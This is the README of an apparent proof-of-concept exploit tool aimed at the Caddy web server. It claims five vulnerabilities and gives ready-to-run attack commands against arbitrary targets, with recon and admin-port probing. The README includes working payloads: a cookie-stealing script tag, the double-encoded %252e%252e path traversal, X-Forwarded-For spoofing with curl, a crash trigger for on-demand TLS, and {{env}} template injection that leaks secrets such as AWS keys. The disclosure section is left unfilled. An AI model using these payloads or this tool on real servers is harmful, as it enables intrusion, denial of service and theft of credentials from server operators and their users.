# Caddy's Dirty Secrets: From XSS to Env Var Exfil

> Five vulnerabilities in the web server that promised to make security effortless.

Tested against **Caddy v2.11.7** (`github.com/caddyserver/caddy/v2`, Go 1.26.0).

---

## Findings

| ID | Name | CWE | Requires |
|----|------|-----|----------|
| F1 | XSS via `{{markdown}}` | CWE-79 | `templates` middleware + user-controlled markdown input |
| F2 | Path traversal via `path_regexp` rewrite | CWE-22 | `path_regexp` rewrite + path-based access control |
| F3 | Nil pointer crash in on-demand TLS | CWE-476 | On-demand TLS enabled without `permission` endpoint |
| F4 | XFF spoofing bypasses `client_ip` guard | CWE-290 | `trusted_proxies` + `client_ip` matcher as access control |
| F5 | Env var exfil via proxied templates | CWE-1336 | `templates` on a proxied route + backend injection point |

> **None of these require a default Caddy install to be exploitable. Each targets a documented, real-world configuration pattern.**

---

## Requirements

- Python 3.8+
- No external dependencies — stdlib only

---

## Usage

```bash
python3 caddy-poc.py --vuln <VULN> --target <URL> [options]
```

### Options

| Flag | Description |
|------|-------------|
| `--vuln` | `xss`, `path-traversal`, `nil-pointer`, `xff-spoof`, `template-injection`, `all` |
| `--target` | Target base URL (required) |
| `--path` | Known path to probe (skips wordlist) |
| `--recon` | Discover paths before exploiting |
| `--no-verify-ssl` | Skip TLS certificate verification |
| `--user-agent UA` | Custom User-Agent |
| `--cookies K=V` | Cookie header (repeatable) |
| `--header K:V` | Extra request header (repeatable) |
| `--output FILE` | Write findings to file |
| `--rate-limit N` | Max requests per second |

---

## Examples

### Quick check — known path
```bash
# F1: XSS — you already know the markdown endpoint
python3 caddy-poc.py --vuln xss --target https://target.com --path "/?body="

# F2: path traversal — you know the API prefix
python3 caddy-poc.py --vuln path-traversal --target https://target.com --path /api/

# F4: XFF spoof — test a specific guarded path
python3 caddy-poc.py --vuln xff-spoof --target https://target.com --path /admin/
```

### Recon first, then exploit
```bash
# Find markdown endpoints and attempt XSS
python3 caddy-poc.py --vuln xss --target https://target.com --recon

# Find API prefixes with 403 guards and test traversal bypass
python3 caddy-poc.py --vuln path-traversal --target https://target.com --recon

# Find IP-restricted paths and attempt XFF spoof
python3 caddy-poc.py --vuln xff-spoof --target https://target.com --recon

# Run everything — recon + exploit all five findings
python3 caddy-poc.py --vuln all --target https://target.com --recon
```

### With authentication / custom headers
```bash
python3 caddy-poc.py --vuln xss \
  --target https://target.com \
  --recon \
  --cookies "session=abc123" \
  --header "Authorization:Bearer eyJ..." \
  --no-verify-ssl \
  --output results.txt
```

### Rate-limited scan (5 req/s)
```bash
python3 caddy-poc.py --vuln all \
  --target https://target.com \
  --recon \
  --rate-limit 5 \
  --output findings.txt
```

---

## Finding Details

### F1 — XSS via `{{markdown}}`
**File:** `modules/caddyhttp/templates/tplcontext.go:377`

Caddy's `{{markdown}}` template function renders input using Goldmark with `html.WithUnsafe()` and returns `template.HTML` — Go's signal that the string is pre-trusted. Raw HTML in the input passes through unescaped into the response.

**Precondition:** `templates` directive enabled on the route AND user input reaches a `{{markdown ...}}` call.

```
GET /preview?body=<script>alert(document.cookie)</script>
→ 200 OK — script executes in browser
```

---

### F2 — Path traversal via `path_regexp` rewrite
**File:** `modules/caddyhttp/rewrite/rewrite.go:609`

URL rewrites run before path matchers. When a rewrite uses `path_regexp`, the captured group is substituted into the new path via `url.PathUnescape`. Double-encoding a `..` (`%252e%252e` → decoded to `%2e%2e` by HTTP layer → decoded again to `..` by PathUnescape) leaves a dirty path in `r.URL.Path`. The path guard checks this dirty path, finds no match, and skips the block.

**Precondition:** `path_regexp` rewrite rule + a path-scoped `respond 403` or `handle` block protecting routes under the same prefix.

```
GET /api/admin  →  403 Forbidden
GET /api/%252e%252e/admin  →  200 OK
```

> **Note:** `/admin` is a placeholder. The actual protected path depends on the target's route config. Use `--recon` to discover real guarded paths.

---

### F3 — Nil pointer crash in on-demand TLS
**File:** `modules/caddytls/automation.go:338`

On-demand TLS provisions a `DecisionFunc` closure that holds a pointer to the `permission` field. If `on_demand` is set to an empty object (non-nil) but `permission` is omitted, `noProtections` is set to `true` during provisioning and no nil-check guards the closure. The first TLS handshake for an uncached domain calls `permission.CertificateAllowed()` on a nil pointer — the process crashes, taking all connections with it.

**Precondition:** `on_demand: {}` in the TLS automation config without a `permission` endpoint.

```bash
# Any TLS connection to a domain not yet in Caddy's cert cache
curl https://newdomain.target.com
# → connection reset — Caddy process is now dead
```

---

### F4 — XFF spoofing bypasses `client_ip` guard
**File:** `modules/caddyhttp/server.go:1954`

When `trusted_proxies` is configured, Caddy reads the leftmost value of `X-Forwarded-For` as the client IP. If your connecting IP is in the trusted range, you fully control what Caddy believes your IP is. The `client_ip` matcher evaluates this attacker-controlled value.

**Precondition:** `trusted_proxies` configured + `client_ip` matcher used as an access control guard. Your connecting IP must be in the trusted range (e.g. behind a CDN or load balancer the target trusts).

```bash
# Blocked
curl https://target.com/admin
→ 403

# Spoofed
curl https://target.com/admin -H "X-Forwarded-For: 10.0.0.1"
→ 200
```

**Fix:** `trusted_proxies_strict` — walks XFF right-to-left, uses the rightmost non-trusted IP instead of the leftmost.

---

### F5 — Env var exfil via proxied templates
**File:** `modules/caddyhttp/templates/tplcontext.go:279`

Caddy's `{{env}}` function has no allowlist — it returns any environment variable by name. When `templates` is enabled on a route that also uses `reverse_proxy`, Caddy processes the backend's response through the template engine before forwarding it to the client. If you can inject `{{env "SECRET"}}` into any HTML response the backend serves (stored XSS, error message reflection, debug endpoint, RCE), Caddy substitutes the real value into every response.

**Precondition:** `templates` on a proxied route + an injection point on the upstream backend.

```
# Inject into backend response:
{{env "DATABASE_URL"}}
{{env "AWS_SECRET_ACCESS_KEY"}}
{{env "SECRET_KEY"}}

# Caddy substitutes before the response leaves the server.
# Every visitor receives the real value.
```

---

## Recon Mode

`--recon` runs target discovery before attempting exploits:

- **JS crawl** — seeds from `/`, `/index.html`, `/static/js/`, `/assets/`, extracts endpoint paths from `fetch()`, `axios`, `url:`, `path:`, `router.get()` and similar patterns
- **Admin API probe** — checks ports 2019–2023, 8080, 8443 for exposed Caddy admin endpoints (`/config/`, `/load`, `/debug/pprof/`, etc.)
- **Path fuzzing** — probes wordlists augmented with JS-extracted paths for 403-guarded routes, markdown reflection, and XFF response changes

---

## Output

All findings print to stdout with colour codes. Use `--output` to save a clean (no ANSI) copy:

```bash
python3 caddy-poc.py --vuln all --target https://target.com --recon --output report.txt
```

---

## Legal

Only use against systems you own or have explicit written authorisation to test.

---

## Disclosure

*Responsible disclosure timeline: [fill in before publishing]*

---

*AI-assisted research. Tested and verified by the author on Caddy v2.11.7.*
